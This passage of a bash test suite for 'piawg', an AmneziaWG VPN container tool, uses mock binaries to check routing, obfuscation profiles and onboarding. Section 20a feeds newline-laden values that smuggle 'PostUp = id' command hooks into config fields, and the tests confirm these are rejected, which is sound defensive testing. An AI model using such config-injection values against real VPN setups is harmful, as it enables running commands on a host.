  PIAWG_DIR="$MACV_DIR" REAL_AWG="$MOCK_AWG" "$PIAWG_BIN" -obfs 3.1 -y >/dev/null
grep -q "ip -4 route replace 10.8.1.0/24 dev awg0 table 201" "$IPV_LOG" || fail "macvlan piawg -obfs did not restore table 201 route"
grep -q '^70:' "$IPV_STATE/rules" && grep -q '^80:' "$IPV_STATE/rules" || fail "macvlan piawg -obfs did not restore ip rules pref 70 & 80"
grep -q "iptables -t filter -I FORWARD 1 -i eth0 -o ctscrub0 -j ACCEPT" "$IPV_LOG" || fail "macvlan piawg -obfs did not re-pin ctscrub0 FORWARD 1"
! grep -q "noprefixroute" "$IPV_LOG" || fail "macvlan piawg -obfs unexpectedly added peer /32 onto eth0"
[[ ! -f "$MACV_IPS" ]] || fail "macvlan piawg -obfs unexpectedly created ipvlan state file"
dbg_macv=$(PATH="$IPV_BIN:$PATH" IPV_STATE_DIR="$IPV_STATE" IPV_LOG="$IPV_LOG" MOCK_MODE="macvlan_ct" PIAWG_DIR="$MACV_DIR" REAL_AWG="$MOCK_AWG" "$PIAWG_BIN" -d 2>&1 || true)
echo "$dbg_macv" | grep -q "macvlan conntrack scrubber & LAN bypass routing active" || fail "piawg -d did not report active macvlan scrubber & LAN bypass"
! echo "$dbg_macv" | grep -q "unbound variable" || fail "piawg -d hit unbound variable on macvlan"
rm -f "$IPV_STATE/ctscrub0"
pass "automatic ipvlan/macvlan veth conntrack scrubber, live PIAWG_LAN_BYPASS peer sync, teardown & host shim-br0 immunity"

# 20. Audit regressions: newline injection block, site-to-site AllowedIPs filter, entrypoint symlink guard & VLAN NIC sync
# 20a. Reject multi-line values in PIAWG_DNS1 / PIAWG_DNS2 / PIAWG_ALLOWED_IPS (entrypoint & CLI)
if PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$TMP_ROOT/nl_dns1" PIAWG_HOST="vpn.example.com" PIAWG_DNS1=$'1.1.1.1\nPostUp = id' REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" &>/dev/null; then
  fail "entrypoint accepted newline in PIAWG_DNS1"
fi
if PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$TMP_ROOT/nl_dns2" PIAWG_HOST="vpn.example.com" PIAWG_DNS2=$'8.8.8.8\nPreUp = id' REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" &>/dev/null; then
  fail "entrypoint accepted newline in PIAWG_DNS2"
fi
if PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$TMP_ROOT/nl_aips" PIAWG_HOST="vpn.example.com" PIAWG_ALLOWED_IPS=$'0.0.0.0/0\n0.0.0.0/0' REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" &>/dev/null; then
  fail "entrypoint accepted newline in PIAWG_ALLOWED_IPS"
fi
if PIAWG_DIR="$TEST_DIR" PIAWG_DNS1=$'1.1.1.1\nPostUp = id' "$PIAWG_BIN" -a nlcli -y &>/dev/null; then
  fail "piawg CLI accepted newline in PIAWG_DNS1"
fi
if PIAWG_DIR="$TEST_DIR" PIAWG_ALLOWED_IPS=$'0.0.0.0/0\n::/0' "$PIAWG_BIN" -a nlcli2 -y &>/dev/null; then
  fail "piawg CLI accepted newline in PIAWG_ALLOWED_IPS"
fi

# 20b. ipvlan + PIAWG_LAN_BYPASS must ignore site-to-site /24 and non-VPN /32 AllowedIPs on peers
S2S_DIR="$TMP_ROOT/s2s_ipvlan"
S2S_IPS="$TMP_ROOT/s2s_ips.state"
mkdir -p "$IPV_STATE"
echo "0:	from all lookup local" > "$IPV_STATE/rules"
PATH="$IPV_BIN:$PATH" IPV_STATE_DIR="$IPV_STATE" IPV_LOG="$IPV_LOG" MOCK_MODE="ipvlan_ct" \
  PIAWG_SYS_CLASS_NET="$IPV_SYS" PIAWG_IPVLAN_STATE="$S2S_IPS" PIAWG_ENTRYPOINT_INIT_ONLY=1 \
  PIAWG_DIR="$S2S_DIR" PIAWG_HOST="vpn.example.com" PIAWG_LAN_BYPASS="192.168.1.0/24" REAL_AWG="$MOCK_AWG" \
  "$ENTRYPOINT_BIN" >/dev/null
cat >> "$S2S_DIR/awg0.conf" << 'EOF'

[Peer]
PublicKey = MOCK_PUB_S2S
AllowedIPs = 10.8.1.9/32, 192.168.50.0/24, 192.168.1.50/32, 10.8.1.0/24
EOF
: > "$IPV_LOG"
PATH="$IPV_BIN:$PATH" IPV_STATE_DIR="$IPV_STATE" IPV_LOG="$IPV_LOG" MOCK_MODE="ipvlan_ct" \
  PIAWG_SYS_CLASS_NET="$IPV_SYS" PIAWG_IPVLAN_STATE="$S2S_IPS" PIAWG_ENTRYPOINT_INIT_ONLY=1 \
  PIAWG_TEST_IPVLAN_SCRUBBER=1 PIAWG_DIR="$S2S_DIR" REAL_AWG="$MOCK_AWG" \
  "$ENTRYPOINT_BIN" >/dev/null
grep -qx "10.8.1.9" "$S2S_IPS" || fail "ipvlan LAN bypass missed valid VPN peer 10.8.1.9/32"
! grep -qE "192\.168\.|10\.8\.1\.0" "$S2S_IPS" || fail "ipvlan LAN bypass registered non-VPN or /24 AllowedIPs on eth0"

# 20c. entrypoint.sh must refuse symlinks on awg0.conf / setupVars.conf
SYM_DIR="$TMP_ROOT/ep_symlink"
mkdir -p "$SYM_DIR"
touch "$TMP_ROOT/outside_target"
ln -s "$TMP_ROOT/outside_target" "$SYM_DIR/setupVars.conf"
if PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$SYM_DIR" PIAWG_HOST="vpn.example.com" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" &>/dev/null; then
  fail "entrypoint followed symlinked setupVars.conf"
fi

# 20d. VLAN interface containing '.' and indented PostUp updates cleanly without regex wildcard collision
VLAN_DIR="$TMP_ROOT/vlan_nic"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$VLAN_DIR" PIAWG_EGRESS_DEV="br0.10" PIAWG_HOST="vpn.example.com" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null
sed -i 's/^PostUp =/  PostUp =/; s/^PostDown =/  PostDown =/' "$VLAN_DIR/awg0.conf"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$VLAN_DIR" PIAWG_EGRESS_DEV="eth0.20" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null
grep -q -- "-o eth0.20 -j MASQUERADE" "$VLAN_DIR/awg0.conf" || fail "indented VLAN egress NIC did not update from br0.10 to eth0.20"
! grep -q -- "br0.10" "$VLAN_DIR/awg0.conf" || fail "stale VLAN egress NIC br0.10 remained in awg0.conf"
pass "security & edge-case audit regressions (newline injection, site-to-site AllowedIPs filter, entrypoint symlinks & VLAN NIC sync)"

# 21. piawg -obfs (Phase 1): 0-client tolerance, non-TTY guardrail, full 2.0/3.1/1.5/utr/rotate matrix, STUN I1, live reload verify & -d profile detection
OBFS_BIN="$TMP_ROOT/mock_obfs_bin"
OBFS_LIVE_CONF="$TMP_ROOT/mock_live_awg0.conf"
OBFS_RELOAD_LOCK="$TMP_ROOT/piawg.reloading"
OBFS_LOCK_SEEN="$TMP_ROOT/reload_lock_seen"
mkdir -p "$OBFS_BIN"

cat > "$OBFS_BIN/awg" << 'EOF'
#!/bin/bash
case "${1:-}" in
  genkey)
    echo "MOCK_HPK_$(python3 -c 'import secrets; print(secrets.token_hex(12))')"
    ;;
  genpsk)
    echo "MOCK_PSK_$(python3 -c 'import secrets; print(secrets.token_hex(12))')"
    ;;
  pubkey)
    read -r priv
    echo "MOCK_PUB_${priv}"
    ;;
  syncconf)
    exit 0
    ;;
  show)
    if [[ "${3:-}" == "dump" ]]; then
      printf 'SERVER_PRIV\tSERVER_PUB\t443\toff\n'
      exit 0
    fi
    [[ -f "$OBFS_LIVE_CONF" ]] || exit 1
    python3 - "$OBFS_LIVE_CONF" << 'PY'
import re, sys
path = sys.argv[1]
print("interface: awg0")
print("  public key: SERVER_PUB")
print("  private key: (hidden)")
in_i = False
with open(path) as f:
    for line in f:
        s = line.strip()
        if re.match(r'^\[Interface\]', s):
            in_i = True
            continue
        if s.startswith('['):
            in_i = False
            continue
        if not in_i or '=' not in s or s.startswith('#'):
            continue
        k, v = [x.strip() for x in s.split('=', 1)]
        kl = k.lower()
        if kl == "listenport":
            print(f"  listening port: {v}")
        elif kl in ("jc", "jmin", "jmax", "s1", "s2", "s3", "s4", "h1", "h2", "h3", "h4", "i1", "i2", "i3", "i4", "i5"):
            print(f"  {kl}: {v}")
        elif kl == "headerprotectionkey":
            print(f"  header protection key: {v}")
        elif kl == "randomtrailers":
            print(f"  random trailers: {v}")
        elif kl == "contentpaddingaddition":
            print(f"  content padding addition: {v}")
        elif kl == "disablecookies":
            print(f"  disable cookies: {v}")
        elif kl == "rekeyaftertime":
            print(f"  rekey after time: {v}")
        elif kl == "keepalivetimeout":
            print(f"  keepalive timeout: {v}")
PY
    ;;
  *)
    exit 1
    ;;
esac
EOF

cat > "$OBFS_BIN/awg-quick" << 'EOF'
#!/bin/bash
action="${1:-}"
target="${2:-}"
if [[ -f "$OBFS_RELOAD_LOCK" ]]; then
  echo "$action" >> "$OBFS_LOCK_SEEN"
fi
case "$action" in
  down)
    rm -f "$OBFS_LIVE_CONF"
    exit 0
    ;;
  up)
    cp "$target" "$OBFS_LIVE_CONF"
    if [[ -n "${MOCK_BG_PIDFILE:-}" ]]; then
      # Simulate amneziawg-go background daemon and verify stdin is detached from PTY
      [[ ! -t 0 ]] && echo "stdin_not_tty" > "${MOCK_BG_PIDFILE}.tty"
      (sleep 30) </dev/null >/dev/null 2>&1 &
      echo "$!" > "$MOCK_BG_PIDFILE"
    fi
    exit 0
    ;;
  strip)
    cat "$target"
    exit 0
    ;;
  *)
    exit 1
    ;;
esac
EOF

cat > "$OBFS_BIN/ip" << 'EOF'
#!/bin/bash
case "$*" in
  "link show awg0")
    if [[ -f "$OBFS_LIVE_CONF" ]]; then
      echo "99: awg0: <POINTOPOINT,NOARP,UP,LOWER_UP> mtu 1280 qdisc noqueue state UNKNOWN"
      exit 0
    fi
    exit 1
    ;;
  "link show docker0")
    exit 0
    ;;
  "route show default")
    echo "default via 192.168.1.1 dev eth0"
    exit 0
    ;;
  *)
    exit 0
    ;;
esac
EOF

cat > "$OBFS_BIN/iptables" << 'EOF'
#!/bin/bash
if [[ "$*" == *"-t nat -S"* ]]; then
  echo "-A POSTROUTING -o eth0 -j MASQUERADE"
  exit 0
fi
if [[ "$*" == *"-t filter -S"* || "$*" == *"-S"* ]]; then
  echo "-A FORWARD -p tcp -m tcp --tcp-flags SYN,RST SYN -j TCPMSS --clamp-mss-to-pmtu"
  exit 0
fi
exit 0
EOF

cat > "$OBFS_BIN/ss" << 'EOF'
#!/bin/bash
echo "UNCONN 0 0 0.0.0.0:443 0.0.0.0:*"
exit 0
EOF

cat > "$OBFS_BIN/sysctl" << 'EOF'
#!/bin/bash
if [[ "${1:-}" == "-n" && "${2:-}" == "net.ipv4.ip_forward" ]]; then
  echo "1"
  exit 0
fi
exit 0
EOF

cat > "$OBFS_BIN/pgrep" << 'EOF'
#!/bin/bash
exit 0
EOF

cat > "$OBFS_BIN/systemctl" << 'EOF'
#!/bin/bash
case "${1:-}" in
  is-active)  echo "active"; exit 0 ;;
  is-enabled) echo "enabled"; exit 0 ;;
  *) exit 0 ;;
esac
EOF

chmod +x "$OBFS_BIN/awg" "$OBFS_BIN/awg-quick" "$OBFS_BIN/ip" "$OBFS_BIN/iptables" "$OBFS_BIN/ss" "$OBFS_BIN/sysctl" "$OBFS_BIN/pgrep" "$OBFS_BIN/systemctl"

# 21a. 0-client direct piawg -obfs 3.1 -y tolerance + reload lock + first client inherits 3.1
ZERO_OBFS_DIR="$TMP_ROOT/zero_obfs"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$ZERO_OBFS_DIR" PIAWG_HOST="vpn.example.com" PIAWG_PORT="443" REAL_AWG="$OBFS_BIN/awg" "$ENTRYPOINT_BIN" >/dev/null
rm -rf "$ZERO_OBFS_DIR/configs"
[[ ! -f "$ZERO_OBFS_DIR/.obfs_initialized" ]] || fail ".obfs_initialized should not exist before first obfs/add"
rm -f "$OBFS_LOCK_SEEN" "$OBFS_LIVE_CONF"

PATH="$OBFS_BIN:$PATH" \
OBFS_LIVE_CONF="$OBFS_LIVE_CONF" \
OBFS_RELOAD_LOCK="$OBFS_RELOAD_LOCK" \
OBFS_LOCK_SEEN="$OBFS_LOCK_SEEN" \
PIAWG_RELOAD_LOCK="$OBFS_RELOAD_LOCK" \
PIAWG_TEST_DOCKER=1 \
PIAWG_SKIP_SYNC=0 \
PIAWG_DIR="$ZERO_OBFS_DIR" \
REAL_AWG="$OBFS_BIN/awg" \
AWG_QUICK="$OBFS_BIN/awg-quick" \
  "$PIAWG_BIN" -obfs 3.1 -y >/dev/null

[[ -f "$ZERO_OBFS_DIR/.obfs_initialized" ]] || fail "0-client piawg -obfs 3.1 -y did not write .obfs_initialized"
[[ ! -f "$OBFS_RELOAD_LOCK" ]] || fail "reload lock file was not cleaned up after piawg -obfs"
grep -q "down" "$OBFS_LOCK_SEEN" && grep -q "up" "$OBFS_LOCK_SEEN" || fail "reload lock was not held during awg-quick down/up"
grep -q "^HeaderProtectionKey = MOCK_HPK_" "$ZERO_OBFS_DIR/awg0.conf" || fail "0-client piawg -obfs 3.1 did not write HeaderProtectionKey"

# First client added after piawg -obfs 3.1 inherits 3.1 directly
PIAWG_DIR="$ZERO_OBFS_DIR" PIAWG_SKIP_SYNC=1 REAL_AWG="$OBFS_BIN/awg" "$PIAWG_BIN" -a first31 -y >/dev/null
grep -q "^HeaderProtectionKey = MOCK_HPK_" "$ZERO_OBFS_DIR/configs/first31.conf" || fail "piawg -a after -obfs 3.1 did not inherit HeaderProtectionKey"
grep -q "^RandomTrailers = on$" "$ZERO_OBFS_DIR/configs/first31.conf" || fail "piawg -a after -obfs 3.1 did not inherit RandomTrailers"

# 21b. Non-TTY without -y when clients > 0 must fail cleanly with explicit -y/--yes error
nontty_rc=0
nontty_out=$(PIAWG_DIR="$ZERO_OBFS_DIR" PIAWG_SKIP_SYNC=1 REAL_AWG="$OBFS_BIN/awg" "$PIAWG_BIN" -obfs 2.0 </dev/null 2>&1) || nontty_rc=$?
(( nontty_rc != 0 )) || fail "non-TTY piawg -obfs without -y succeeded despite existing clients"
echo "$nontty_out" | grep -q -- "-y" || fail "non-TTY piawg -obfs error did not mention -y/--yes (got: $nontty_out)"
grep -q "^HeaderProtectionKey = MOCK_HPK_" "$ZERO_OBFS_DIR/awg0.conf" || fail "aborted non-TTY piawg -obfs modified awg0.conf"

# 21c. Full upgrade/downgrade matrix: 2.0 (default) -> 3.1 -> 1.5 -> utr -> rotate -> 2.0 (+ 3.1 rotate HPK check)
MAT_DIR="$TMP_ROOT/obfs_matrix"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$MAT_DIR" PIAWG_HOST="vpn.example.com" PIAWG_PORT="443" REAL_AWG="$OBFS_BIN/awg" "$ENTRYPOINT_BIN" >/dev/null
cp "$MAT_DIR/awg0.conf" "$OBFS_LIVE_CONF"
PIAWG_DIR="$MAT_DIR" PIAWG_SKIP_SYNC=1 REAL_AWG="$OBFS_BIN/awg" "$PIAWG_BIN" -a active1 -y >/dev/null
PIAWG_DIR="$MAT_DIR" PIAWG_SKIP_SYNC=1 REAL_AWG="$OBFS_BIN/awg" "$PIAWG_BIN" -a disabled1 -y >/dev/null
PIAWG_DIR="$MAT_DIR" PIAWG_SKIP_SYNC=1 REAL_AWG="$OBFS_BIN/awg" "$PIAWG_BIN" -off disabled1 -y >/dev/null

validate_obfs_state() {
  local expected_profile="$1"
  python3 - "$MAT_DIR/awg0.conf" "$MAT_DIR/configs/active1.conf" "$MAT_DIR/configs/disabled1.conf" "$expected_profile" << 'PY'
import re, sys

srv_path, c1_path, c2_path, prof = sys.argv[1:5]
ALL_31 = {
    "HeaderProtectionKey", "RandomTrailers", "ContentPaddingAddition",
    "DisableCookies", "RekeyAfterTime", "RekeyTimeout",
    "RejectAfterTime", "KeepaliveTimeout", "MaxHandshakeAttempts",
}
ALL_OBFS = {"Jc", "Jmin", "Jmax", "S1", "S2", "S3", "S4", "H1", "H2", "H3", "H4", "I1", "I2", "I3", "I4", "I5"} | ALL_31

def parse_iface(path):
    res = {}
    in_i = False
    with open(path) as f:
        for line in f:
            s = line.strip()
            if re.match(r'^\[Interface\]', s):
                in_i = True
                continue
            if s.startswith('['):
                in_i = False
                continue
            if in_i and '=' in s and not s.startswith('#'):
                k, v = [x.strip() for x in s.split('=', 1)]
                if k in ALL_OBFS:
                    res[k] = v
    return res

srv = parse_iface(srv_path)
c1 = parse_iface(c1_path)
c2 = parse_iface(c2_path)

assert srv == c1, f"Server vs active1 mismatch for {prof}: {srv} != {c1}"
assert srv == c2, f"Server vs disabled1 mismatch for {prof}: {srv} != {c2}"

# I1 RFC 5780 STUN strict check
i1 = srv.get("I1", "")
m = re.match(r'^<b 0x0001([0-9a-f]{4})2112a442><r 12><b 0x0026([0-9a-f]{4})><r (8|12|16|20|24|28|32)>$', i1)
assert m, f"Invalid STUN I1: {i1}"
msg_len = int(m.group(1), 16)
attr_len = int(m.group(2), 16)
pad_len = int(m.group(3))
assert attr_len == pad_len, f"STUN attr_len {attr_len} != pad_len {pad_len}"
assert msg_len == 4 + pad_len, f"STUN msg_len {msg_len} != 4 + {pad_len}"
assert 32 <= 20 + msg_len <= 56, f"STUN total len {20 + msg_len} out of 32..56"
assert not any(tag in i1 for tag in ("<c>", "<rc", "<rd")), f"Forbidden tag in I1: {i1}"
for stale_i in ("I2", "I3", "I4", "I5"):
    assert stale_i not in srv, f"Stale {stale_i} present in {prof}"

jc, jmin, jmax = int(srv["Jc"]), int(srv["Jmin"]), int(srv["Jmax"])
assert 3 <= jc <= 6 and 10 <= jmin <= 50 and jmin + 10 <= jmax <= 120 and jmin < jmax, f"Invalid J params: {jc}, {jmin}, {jmax}"

if prof == "3.1":
    req = {"Jc", "Jmin", "Jmax", "S1", "S2", "S3", "S4", "H1", "H2", "H3", "H4", "I1",
           "HeaderProtectionKey", "RandomTrailers", "ContentPaddingAddition",
           "DisableCookies", "RekeyAfterTime", "KeepaliveTimeout"}
    assert set(srv.keys()) == req, f"3.1 keys mismatch: {set(srv.keys()) ^ req}"
    assert [srv[f"H{i}"] for i in range(1, 5)] == ["1", "2", "3", "4"]
    s_vals = [int(srv[f"S{i}"]) for i in range(1, 5)]
    assert len(set(s_vals)) == 1 and s_vals[0] >= 12, f"Invalid 3.1 S1-S4: {s_vals}"
    assert srv["RandomTrailers"] == "on" and srv["DisableCookies"] == "on"
    assert srv["ContentPaddingAddition"] == "10-100", f"3.1 ContentPaddingAddition mismatch: {srv['ContentPaddingAddition']}"
elif prof == "2.0":
    req = {"Jc", "Jmin", "Jmax", "S1", "S2", "S3", "S4", "H1", "H2", "H3", "H4", "I1"}
    assert set(srv.keys()) == req, f"2.0 keys mismatch: {set(srv.keys()) ^ req}"
    assert not (set(srv.keys()) & ALL_31), "Stale 3.1 keys in 2.0"
    intervals = []
    for i in range(1, 5):
        hm = re.match(r'^(\d+)-(\d+)$', srv[f"H{i}"])
        assert hm, f"2.0 H{i} not range: {srv[f'H{i}']}"
        lo, hi = int(hm.group(1)), int(hm.group(2))
        assert 4 < lo < hi <= 4294967295
        intervals.append((lo, hi))
    intervals.sort()
    for a, b in zip(intervals, intervals[1:]):
        assert a[1] < b[0], f"Overlapping 2.0 H ranges: {intervals}"
    s1, s2, s3 = int(srv["S1"]), int(srv["S2"]), int(srv["S3"])
    assert len({148 + s1, 92 + s2, 64 + s3}) == 3, "2.0 S1/S2/S3 collision"
elif prof == "utr":
    req = {"Jc", "Jmin", "Jmax", "S1", "S2", "S3", "S4", "H1", "H2", "H3", "H4", "I1"}
    assert set(srv.keys()) == req, f"utr keys mismatch: {set(srv.keys()) ^ req}"
    h_vals = []
    for i in range(1, 5):
        assert re.match(r'^\d+$', srv[f"H{i}"]), f"utr H{i} must be single int: {srv[f'H{i}']}"
        h_vals.append(int(srv[f"H{i}"]))
    assert len(set(h_vals)) == 4 and all(v > 4 for v in h_vals)
    s1, s2, s3 = int(srv["S1"]), int(srv["S2"]), int(srv["S3"])
    assert len({148 + s1, 92 + s2, 64 + s3}) == 3, "utr S1/S2/S3 collision"
elif prof == "1.5":
    req = {"Jc", "Jmin", "Jmax", "S1", "S2", "H1", "H2", "H3", "H4", "I1"}
    assert set(srv.keys()) == req, f"1.5 keys mismatch: {set(srv.keys()) ^ req}"
    assert "S3" not in srv and "S4" not in srv
    h_vals = [int(srv[f"H{i}"]) for i in range(1, 5)]
    assert len(set(h_vals)) == 4 and all(v > 4 for v in h_vals)
    assert 148 + int(srv["S1"]) != 92 + int(srv["S2"]), "1.5 S1/S2 collision"
PY
}

run_mat_piawg() {
  PATH="$OBFS_BIN:$PATH" \
  OBFS_LIVE_CONF="$OBFS_LIVE_CONF" \
  OBFS_RELOAD_LOCK="$OBFS_RELOAD_LOCK" \
  OBFS_LOCK_SEEN="$OBFS_LOCK_SEEN" \
  PIAWG_RELOAD_LOCK="$OBFS_RELOAD_LOCK" \
  PIAWG_TEST_DOCKER=1 \
  PIAWG_SKIP_SYNC=0 \
  PIAWG_DIR="$MAT_DIR" \
  REAL_AWG="$OBFS_BIN/awg" \
  AWG_QUICK="$OBFS_BIN/awg-quick" \
    "$PIAWG_BIN" "$@"
}

# Initial default must be 2.0
validate_obfs_state "2.0"

prev_bk_count=0
for step in "3.1:3.1:Pure AWG 3.1" "rotate:3.1:Pure AWG 3.1" "1.5:1.5:Strict AWG 1.5 (Legacy)" "utr:utr:UniFi Travel Router Compat" "rotate:utr:UniFi Travel Router Compat" "2.0:2.0:Pure AWG 2.0"; do
  IFS=':' read -r cmd_arg exp_prof exp_label <<< "$step"
  old_hpk=""
  if [[ "$cmd_arg" == "rotate" && "$exp_prof" == "3.1" ]]; then
    old_hpk=$(awk -F' *= *' '/^HeaderProtectionKey *=/{print $2; exit}' "$MAT_DIR/awg0.conf")
  fi
  run_mat_piawg -obfs "$cmd_arg" -y >/dev/null
  cur_bk_count=$(find "$MAT_DIR/backups" -maxdepth 1 -type f -name 'piawg-backup-*.tgz' | wc -l)
  (( cur_bk_count > prev_bk_count )) || fail "piawg -obfs $cmd_arg did not create a new backup archive"
  prev_bk_count="$cur_bk_count"
  [[ -f "$MAT_DIR/.obfs_initialized" ]] || fail ".obfs_initialized missing after -obfs $cmd_arg"
  validate_obfs_state "$exp_prof"
  if [[ -n "$old_hpk" ]]; then
    new_hpk=$(awk -F' *= *' '/^HeaderProtectionKey *=/{print $2; exit}' "$MAT_DIR/awg0.conf")
    [[ "$new_hpk" != "$old_hpk" ]] || fail "piawg -obfs rotate on 3.1 did not regenerate HeaderProtectionKey"
  fi
  dbg_out=$(run_mat_piawg -d)
  echo "$dbg_out" | grep -q "Active Profile: ${exp_label}" || fail "piawg -d did not identify '${exp_label}' after -obfs $cmd_arg (got: $dbg_out)"
  if [[ "$exp_prof" == "2.0" ]]; then
    echo "$dbg_out" | grep -q "6.6.123+" || fail "piawg -d under 2.0 missing UTR 6.6.123+ compatibility note (got: $dbg_out)"
  fi
  echo "$dbg_out" | grep -q "All core checks passed!" || fail "piawg -d reported false error on valid ${exp_prof} config (got: $dbg_out)"
done

# 21d. Legacy cmd_remove writes .obfs_initialized + backup/restore preserves .obfs_initialized
LEG_DIR="$TMP_ROOT/legacy_rm"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$LEG_DIR" PIAWG_HOST="vpn.example.com" PIAWG_PORT="443" REAL_AWG="$OBFS_BIN/awg" "$ENTRYPOINT_BIN" >/dev/null
PIAWG_DIR="$LEG_DIR" PIAWG_SKIP_SYNC=1 REAL_AWG="$OBFS_BIN/awg" "$PIAWG_BIN" -a oldnode -y >/dev/null
rm -f "$LEG_DIR/.obfs_initialized"
PIAWG_DIR="$LEG_DIR" PIAWG_SKIP_SYNC=1 REAL_AWG="$OBFS_BIN/awg" "$PIAWG_BIN" -r oldnode -y >/dev/null
[[ -f "$LEG_DIR/.obfs_initialized" ]] || fail "cmd_remove did not create .obfs_initialized on legacy server"
PIAWG_TEST_DOCKER=1 PIAWG_DIR="$LEG_DIR" PIAWG_SKIP_SYNC=1 REAL_AWG="$OBFS_BIN/awg" "$PIAWG_BIN" -bk >/dev/null
rm -f "$LEG_DIR/.obfs_initialized"
PIAWG_TEST_DOCKER=1 PIAWG_DIR="$LEG_DIR" PIAWG_SKIP_SYNC=1 REAL_AWG="$OBFS_BIN/awg" "$PIAWG_BIN" -rs 1 -y >/dev/null
[[ -f "$LEG_DIR/.obfs_initialized" ]] || fail "piawg -rs did not restore .obfs_initialized from backup"

pass "piawg -obfs Phase 1 (0-client tolerance, non-TTY guard, 2.0/3.1/1.5/utr/rotate matrix, STUN I1, live reload verify, -d profiles & .obfs_initialized backup/restore)"

# 22. Phase 2: piawg -a first-time onboarding (TTY PTY), interactive piawg -obfs menu (1.5 hidden), non-TTY fallback & .obfs_initialized persistence
P2_NONTTY_DIR="$TMP_ROOT/p2_nontty"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$P2_NONTTY_DIR" PIAWG_HOST="vpn.example.com" PIAWG_PORT="443" REAL_AWG="$OBFS_BIN/awg" "$ENTRYPOINT_BIN" >/dev/null
[[ ! -f "$P2_NONTTY_DIR/.obfs_initialized" ]] || fail "fresh dir should not have .obfs_initialized"

# 22a. Non-TTY piawg -a <name> WITHOUT -y must not hang or fail on EOF, uses default 2.0, and writes .obfs_initialized
PIAWG_DIR="$P2_NONTTY_DIR" PIAWG_SKIP_SYNC=1 REAL_AWG="$OBFS_BIN/awg" "$PIAWG_BIN" -a nontty1 </dev/null >/dev/null
[[ -f "$P2_NONTTY_DIR/configs/nontty1.conf" ]] || fail "non-TTY piawg -a without -y did not create client"
[[ -f "$P2_NONTTY_DIR/.obfs_initialized" ]] || fail "non-TTY piawg -a did not write .obfs_initialized"
[[ "$(grep -cE '^H[1-4] = [0-9]+-[0-9]+$' "$P2_NONTTY_DIR/configs/nontty1.conf")" == "4" ]] || fail "non-TTY piawg -a did not use default 2.0 profile"

# Removing all clients keeps .obfs_initialized intact
PIAWG_DIR="$P2_NONTTY_DIR" PIAWG_SKIP_SYNC=1 REAL_AWG="$OBFS_BIN/awg" "$PIAWG_BIN" -r nontty1 -y >/dev/null
[[ -f "$P2_NONTTY_DIR/.obfs_initialized" ]] || fail "removing all clients deleted .obfs_initialized"

# Helper to run piawg inside a real PTY with scripted inputs
run_pty() {
  python3 - "$@" << 'PY'
import os, pty, select, subprocess, sys, time

timeout = float(sys.argv[1])
inputs = sys.argv[2].split("|") if sys.argv[2] != "__NONE__" else []
cmd = sys.argv[3:]

master, slave = pty.openpty()
proc = subprocess.Popen(cmd, stdin=slave, stdout=slave, stderr=slave, close_fds=True)
os.close(slave)

out = bytearray()
input_idx = 0
deadline = time.monotonic() + timeout
last_read = time.monotonic()

try:
    while True:
        if time.monotonic() > deadline:
            proc.kill()
            sys.stderr.write("PTY_TIMEOUT\n")
            sys.stdout.buffer.write(out)
            sys.exit(124)
        r, _, _ = select.select([master], [], [], 0.1)
        if r:
            try:
                chunk = os.read(master, 4096)
            except OSError:
                break
            if not chunk:
                break
            out.extend(chunk)
            last_read = time.monotonic()
        else:
            if proc.poll() is not None:
                break
            if input_idx < len(inputs) and (time.monotonic() - last_read) >= 0.15:
                os.write(master, (inputs[input_idx] + "\n").encode())
                input_idx += 1
                last_read = time.monotonic()
finally:
    os.close(master)

rc = proc.wait()
sys.stdout.buffer.write(out)
sys.exit(rc)
PY
}

# 22b. Real-TTY piawg -a first-time onboarding: choose 3.1 -> switches & rebuilds without disconnect warning, hides 1.5
P2_PTY31_DIR="$TMP_ROOT/p2_pty31"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$P2_PTY31_DIR" PIAWG_HOST="vpn.example.com" PIAWG_PORT="443" REAL_AWG="$OBFS_BIN/awg" "$ENTRYPOINT_BIN" >/dev/null
cp "$P2_PTY31_DIR/awg0.conf" "$OBFS_LIVE_CONF"
rm -f "$OBFS_LOCK_SEEN"

pty31_out=$(
  PATH="$OBFS_BIN:$PATH" OBFS_LIVE_CONF="$OBFS_LIVE_CONF" OBFS_RELOAD_LOCK="$OBFS_RELOAD_LOCK" \
  OBFS_LOCK_SEEN="$OBFS_LOCK_SEEN" PIAWG_RELOAD_LOCK="$OBFS_RELOAD_LOCK" PIAWG_TEST_DOCKER=1 \
  PIAWG_SKIP_SYNC=0 PIAWG_DIR="$P2_PTY31_DIR" REAL_AWG="$OBFS_BIN/awg" AWG_QUICK="$OBFS_BIN/awg-quick" \
  run_pty 10 "2|n" "$PIAWG_BIN" -a pty31
)
echo "$pty31_out" | grep -q "First-Time Obfuscation Profile Setup" || fail "PTY piawg -a did not show first-time setup menu"
echo "$pty31_out" | grep -q "6.6.123+" || fail "PTY piawg -a menu missing 6.6.123+ UTR note for 2.0"
echo "$pty31_out" | grep -q "piawg -obfs" || fail "PTY piawg -a menu missing piawg -obfs tip"
! echo "$pty31_out" | grep -qE "3\) utr|1\.5" || fail "PTY piawg -a menu leaked hidden utr or 1.5 option"
! echo "$pty31_out" | grep -q "IMMEDIATELY disconnect" || fail "PTY piawg -a 0-client switch showed disconnect warning"
grep -q "down" "$OBFS_LOCK_SEEN" && grep -q "up" "$OBFS_LOCK_SEEN" || fail "PTY piawg -a choosing 3.1 did not rebuild interface"
